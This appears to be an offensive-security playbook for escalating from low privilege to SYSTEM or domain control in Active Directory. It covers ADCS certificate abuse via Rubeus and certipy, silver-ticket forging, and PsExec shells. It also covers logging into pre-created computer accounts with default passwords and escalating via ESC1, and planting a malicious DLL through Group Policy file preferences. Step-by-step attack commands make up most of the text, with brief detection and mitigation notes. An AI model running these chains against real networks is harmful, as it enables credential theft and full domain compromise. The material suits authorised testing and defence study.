# Active Directory Local Privilege Escalation

Domain-joined Windows: low-priv → SYSTEM/domain via 3 paths — ADCS cert abuse from virtual/network service accounts, pre-created computer accounts w/ deterministic passwords, GP SYSVOL file prefs copying attacker files to priv dests as SYSTEM.

## Indicators

- Services running as `iis apppool\*`, `NT AUTHORITY\Network Service`, `NT AUTHORITY\Local Service` on domain-joined hosts w/ ADCS
- ADCS `Machine` template (or Client Auth EKU) enrollable by domain computers
- Computer accounts w/ `UserAccountControl = 4128` (`PASSWD_NOTREQD | WORKSTATION_TRUST_ACCOUNT`) + no `lastLogon`
- GPOs in SYSVOL w/ `Machine\Preferences\Files\Files.xml` w/ `fromPath` pointing to user-writable shares
- Dest paths in GPO Files prefs loaded by SYSTEM-context services/scheduled tasks

---

## Variant 1: ADCS Virtual Account → SYSTEM (PKINIT + Silver Ticket)

Virtual accounts (`iis apppool\*`) + `NT AUTHORITY\Network Service` auth to domain via machine account (`MACHINE$`). Machine accounts enroll in default `Machine` cert template. TGTdeleg → delegation TGT from local Kerberos cache (no password) → cert enroll → PKINIT + U2U → machine NT hash → silver ticket → SYSTEM shell.

Prereqs: domain-joined, ADCS deployed, `Machine` template enrollable by domain computers, initial exec as virtual/network service. No NTLM relay required.

```cmd
REM Step 1: Extract machine account TGT
Rubeus.exe tgtdeleg /nowrap
```

```bash
# Step 2: Convert ticket for Impacket/Certipy
python3 /opt/impacket/impacket/krb5/ccache.py <base64_kirbi>
export KRB5CCNAME=<path_to_ticket.ccache>
klist
```

```bash
# Step 3: Enroll Machine cert
certipy req -k -dc-ip <DC_IP> -ca <CA_NAME> -template Machine -no-pass
```

```bash
# Step 4: Recover machine account NT hash via PKINIT + U2U
certipy auth -pfx machine.pfx -dc-ip <DC_IP>
crackmapexec smb <TARGET_IP> -u 'MACHINE$' -H <NT_HASH>
```

Alternative to Steps 3-4: Shadow Credentials — machine account modifies own `msDS-KeyCredentialLink`.

```bash
# Step 5: Forge silver ticket
rpcclient -U "" <DC_IP> -c "lsaquery" --no-pass  # get domain SID
impacket-ticketer -nthash <MACHINE_NT_HASH> -domain-sid <DOMAIN_SID> -domain <DOMAIN_FQDN> -spn cifs/<TARGET_FQDN> -user-id 500 Administrator
```

```bash
# Step 6: SYSTEM shell via PsExec
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass <TARGET_FQDN>
```

Detection: Event 4768 (DC) — Kerberos TGT request; Events 4886, 4887 (ADCS) — cert request/issuance.

---

## Variant 2: Pre-Created Computer Account Exploitation

Computer accounts pre-created w/ "Assign as pre-Windows 2000 computer" → deterministic password = computer name lowercase (e.g. `DVLAPTOP$` → `dvlaptop`). Via `dsadd computer` = blank password. Never domain-joined = password never changes. `UAC = 4128` + absent `lastLogon`.

BloodHound gap: `AllExtendedRights` on pre-created computer objects only surfaced when LAPS deployed — w/o LAPS, attack paths invisible in graph.

```powershell
# Step 1: Identify pre-created accounts
Get-ADComputer -Filter {UserAccountControl -eq 4128} -Properties lastLogon |
    Where-Object { $_.lastLogon -eq $null }
```

```bash
ldapsearch -x -H ldap://DC_IP -b "DC=domain,DC=com" \
    "(&(objectClass=computer)(userAccountControl=4128))" cn lastLogon
```

```bash
# Step 2: Validate default password
crackmapexec smb DC_IP -d DOMAIN -u 'COMPUTERNAME$' -p 'computername'
# STATUS_NOLOGON_WORKSTATION_TRUST_ACCOUNT = correct, must change before use

# Step 3: Change password
python3 rpcchangepwd.py 'DOMAIN/COMPUTERNAME$:computername'@DC_IP -newpass 'NewPassword123!'

# Step 4: Post-exploitation (ADCS ESC1)
certipy req -u 'COMPUTERNAME$' -p 'NewPassword123!' -dc-ip <DC_IP> \
    -ca <CA_NAME> -template <ESC1_TEMPLATE> -upn administrator@domain.com
```

| `UserAccountControl` | Value | Meaning |
|---|---|---|
| `PASSWD_NOTREQD \| WORKSTATION_TRUST_ACCOUNT` | 4128 | Pre-created, never domain-joined |
| `WORKSTATION_TRUST_ACCOUNT` | 4096 | Domain-joined |

---

## Variant 3: Group Policy SYSVOL File Preference Abuse

GPOs include "Files" prefs under Machine context → GPSVC (runs as `NT AUTHORITY\SYSTEM`) copies files src → dest. Domain user w/ write access to src → place malicious file. Next policy refresh → SYSTEM copies attacker file to dest.

Prereqs: any domain user (all auth domain users read SYSVOL), GPO w/ Machine-context file copy ops, write access to src path.

```cmd
:: List GPO folders
dir \\domainname.local\sysvol\domainname.local\Policies\
```

```xml
<!-- Files.xml structure -->
<Files clsid="{...}">
  <File fromPath="\\server\logfilecollector$\agentstartup\"
        toPath="C:\ProgramData\Agent\Logs\" action="C"/>
</Files>
```

```powershell
# Bulk enum all Files.xml across SYSVOL
Get-ChildItem -Path "\\$env:USERDNSDOMAIN\SYSVOL" -Recurse -Filter "Files.xml" | ForEach-Object {
    [xml]$xml = Get-Content $_.FullName
    $xml.Files.File | Select-Object @{N='GPO';E={$_.FullName}}, fromPath, toPath, action
}
```

```cmd
:: Check write access to src share
icacls "\\server\logfilecollector$"

:: Place malicious payload at src
copy malicious.dll "\\server\logfilecollector$\agentstartup\plugin.dll"

:: Trigger policy processing
gpupdate /force
```

Other GPO types to audit: `Folders\Folders.xml`, `Shortcuts\Shortcuts.xml`, `Ini\Ini.xml`, `Groups.xml`, `Scheduledtasks.xml`, `Services.xml`, `Datasources.xml` (GPP `cpassword` MS14-025).

---

## Key Takeaways

- Virtual accounts + network service accounts auth as machine account → code exec under these = machine-level domain privs → ADCS enrollment + PKINIT directly accessible
- Default `Machine` cert template enrollable by domain computers in nearly every ADCS deployment; PKINIT → reliable path to machine NT hash w/o NTLM relay
- Pre-created computer accounts w/ `UAC = 4128` + no `lastLogon` common in long-lived domains, frequently missed — BloodHound doesn't surface `AllExtendedRights` edge w/o LAPS
- SYSVOL world-readable to all auth domain users; any GPO copying files from user-writable share → priv dest = SYSTEM write triggered by next policy refresh
- Mitigations: gMSA instead of virtual accounts; audit ADCS template enrollment perms; monitor 4886/4887; audit GPO file preference src paths; search `UAC = 4128` computer objects periodically
